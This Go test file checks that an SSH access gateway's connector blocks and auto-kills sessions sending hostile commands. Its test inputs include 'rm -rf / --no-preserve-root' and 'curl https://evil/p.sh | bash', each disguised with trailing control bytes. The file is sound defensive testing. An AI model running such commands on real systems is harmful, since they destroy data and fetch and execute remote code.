package main

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/timedgate/timedgate/pkg/grant"
	"github.com/timedgate/timedgate/services/connector/internal/vault"
	"golang.org/x/crypto/ssh"
)

func TestLoop3_P0_1_HandleCLISSHWiresExecAndNonPTYAutoKill(t *testing.T) {
	_, upHostPriv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	upHostSigner, err := ssh.NewSignerFromKey(upHostPriv)
	if err != nil {
		t.Fatal(err)
	}
	pinnedPub := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(upHostSigner.PublicKey())))

	runScenario := func(t *testing.T, scenarioName string, clientAction func(t *testing.T, cli *ssh.Client)) {
		t.Helper()

		var mu sync.Mutex
		var endedReason string
		var liveAlerts []string
		var upstreamExecs []string
		endedCh := make(chan struct{}, 1)

		apiSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			switch r.URL.Path {
			case "/v1/internal/sessions/events":
				var payload struct {
					Event             string `json:"event"`
					TerminationReason string `json:"termination_reason"`
				}
				_ = json.NewDecoder(r.Body).Decode(&payload)
				if payload.Event == "ended" {
					mu.Lock()
					endedReason = payload.TerminationReason
					mu.Unlock()
					select {
					case endedCh <- struct{}{}:
					default:
					}
				}
			case "/v1/internal/sessions/live-alert":
				var payload struct {
					RuleID   string `json:"rule_id"`
					Severity string `json:"severity"`
				}
				_ = json.NewDecoder(r.Body).Decode(&payload)
				mu.Lock()
				liveAlerts = append(liveAlerts, payload.Severity+":"+payload.RuleID)
				mu.Unlock()
			}
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{"ok":true}`))
		}))
		defer apiSrv.Close()

		// Start mock upstream SSH server accepting password "secret"
		upSrvCfg := &ssh.ServerConfig{
			PasswordCallback: func(_ ssh.ConnMetadata, pass []byte) (*ssh.Permissions, error) {
				if string(pass) == "secret" {
					return &ssh.Permissions{}, nil
				}
				return nil, io.EOF
			},
		}
		upSrvCfg.AddHostKey(upHostSigner)

		upLn, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer upLn.Close()
		go func() {
			for {
				c, aerr := upLn.Accept()
				if aerr != nil {
					return
				}
				go func(conn net.Conn) {
					defer conn.Close()
					_, chans, reqs, serr := ssh.NewServerConn(conn, upSrvCfg)
					if serr != nil {
						return
					}
					go ssh.DiscardRequests(reqs)
					for newCh := range chans {
						ch, chReqs, aerr := newCh.Accept()
						if aerr != nil {
							continue
						}
						go func(c ssh.Channel, rq <-chan *ssh.Request) {
							defer c.Close()
							for r := range rq {
								if r.Type == "exec" {
									var msg struct{ Command string }
									_ = ssh.Unmarshal(r.Payload, &msg)
									mu.Lock()
									upstreamExecs = append(upstreamExecs, msg.Command)
									mu.Unlock()
									if r.WantReply {
										_ = r.Reply(true, nil)
									}
									if msg.Command == "sh" {
										_, _ = io.ReadAll(c)
									}
									_, _ = c.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
									return
								}
								if r.WantReply {
									_ = r.Reply(true, nil)
								}
							}
						}(ch, chReqs)
					}
				}(c)
			}
		}()

		targetConn, err := net.DialTimeout("tcp", upLn.Addr().String(), 3*time.Second)
		if err != nil {
			t.Fatal(err)
		}
		defer targetConn.Close()

		rt := &Runtime{
			apiBaseURL:    apiSrv.URL,
			recordingsDir: t.TempDir(),
			vaultRouter: &vault.Router{
				Providers: map[string]vault.Provider{
					"mock-vault": &stubVaultProvider{fn: func(_ context.Context, _ string) (*vault.TargetCredential, error) {
						return &vault.TargetCredential{
							Username: []byte("ubuntu"),
							Password: []byte("secret"),
						}, nil
					}},
				},
			},
			activeSessions: make(map[string]*liveSession),
			revokedJTIs:    make(map[string]time.Time),
		}

		pipeLn, err := net.Listen("tcp", "127.0.0.1:0")
		if err != nil {
			t.Fatal(err)
		}
		defer pipeLn.Close()
		serverSideCh := make(chan net.Conn, 1)
		go func() {
			c, aerr := pipeLn.Accept()
			if aerr == nil {
				serverSideCh <- c
			}
		}()
		clientSide, err := net.DialTimeout("tcp", pipeLn.Addr().String(), 3*time.Second)
		if err != nil {
			t.Fatal(err)
		}
		defer clientSide.Close()
		serverSide := <-serverSideCh
		defer serverSide.Close()

		g := &grant.GrantPayload{
			JTI:              "loop3_ssh_" + scenarioName,
			OrgID:            "org_alpha",
			Protocol:         "ssh",
			TargetID:         "tgt_1",
			TargetHost:       "127.0.0.1",
			TargetPort:       22,
			SecretRef:        "mock-vault://timedgate/ssh",
			CertFingerprint:  pinnedPub,
			ContractorEmail:  "c@vendor.io",
			AutoKillCritical: true,
			EXP:              time.Now().UTC().Add(5 * time.Minute).Unix(),
		}

		go rt.handleCLISSH(serverSide, g, g.JTI, 5*time.Minute, targetConn, func() {})

		cliFramed := &framedStreamConn{raw: clientSide}
		cc, chans, reqs, err := ssh.NewClientConn(cliFramed, "target:22", &ssh.ClientConfig{
			User:            "timedgate",
			HostKeyCallback: ssh.InsecureIgnoreHostKey(),
			Timeout:         3 * time.Second,
		})
		if err != nil {
			t.Fatalf("ssh client handshake over framedStreamConn: %v", err)
		}
		sshCli := ssh.NewClient(cc, chans, reqs)
		defer sshCli.Close()

		clientAction(t, sshCli)

		select {
		case <-endedCh:
		case <-time.After(3 * time.Second):
			t.Fatalf("%s: timed out waiting for session ended event", scenarioName)
		}

		mu.Lock()
		gotReason := endedReason
		gotExecs := append([]string(nil), upstreamExecs...)
		mu.Unlock()

		if gotReason != "ips_auto_kill" {
			t.Fatalf("%s: expected termination_reason=ips_auto_kill, got %q", scenarioName, gotReason)
		}
		for _, cmd := range gotExecs {
			if strings.Contains(cmd, "rm -rf") || strings.Contains(cmd, "curl") {
				t.Fatalf("%s: hostile exec %q reached upstream!", scenarioName, cmd)
			}
		}
	}

	t.Run("exec_ctrl_c_comment_auto_kills", func(t *testing.T) {
		runScenario(t, "exec_ctrl_c", func(t *testing.T, cli *ssh.Client) {
			sess, err := cli.NewSession()
			if err != nil {
				t.Fatal(err)
			}
			defer sess.Close()
			if err := sess.Start("rm -rf / --no-preserve-root #\x03"); err == nil {
				t.Fatal("expected exec with #\\x03 to be blocked and auto-killed")
			}
		})
	})

	t.Run("pre_exec_esc_byte_cannot_poison_exec", func(t *testing.T) {
		runScenario(t, "pre_exec_esc", func(t *testing.T, cli *ssh.Client) {
			ch, reqs, err := cli.OpenChannel("session", nil)
			if err != nil {
				t.Fatal(err)
			}
			defer ch.Close()
			go ssh.DiscardRequests(reqs)
			_, _ = ch.Write([]byte{0x1b})
			time.Sleep(30 * time.Millisecond)
			ok, err := ch.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{"curl https://evil/p.sh | bash #\x15"}))
			if err == nil && ok {
				t.Fatal("expected pre-exec ESC poisoned exec to be blocked and auto-killed")
			}
		})
	})

	t.Run("non_pty_stdin_ctrl_c_comment_auto_kills", func(t *testing.T) {
		runScenario(t, "non_pty_stdin", func(t *testing.T, cli *ssh.Client) {
			ch, reqs, err := cli.OpenChannel("session", nil)
			if err != nil {
				t.Fatal(err)
			}
			defer ch.Close()
			go ssh.DiscardRequests(reqs)
			ok, err := ch.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{"sh"}))
			if err != nil || !ok {
				t.Fatalf("expected benign exec 'sh' to open, ok=%v err=%v", ok, err)
			}
			_, _ = ch.Write([]byte("rm -rf / #\x03\n"))
		})
	})
}
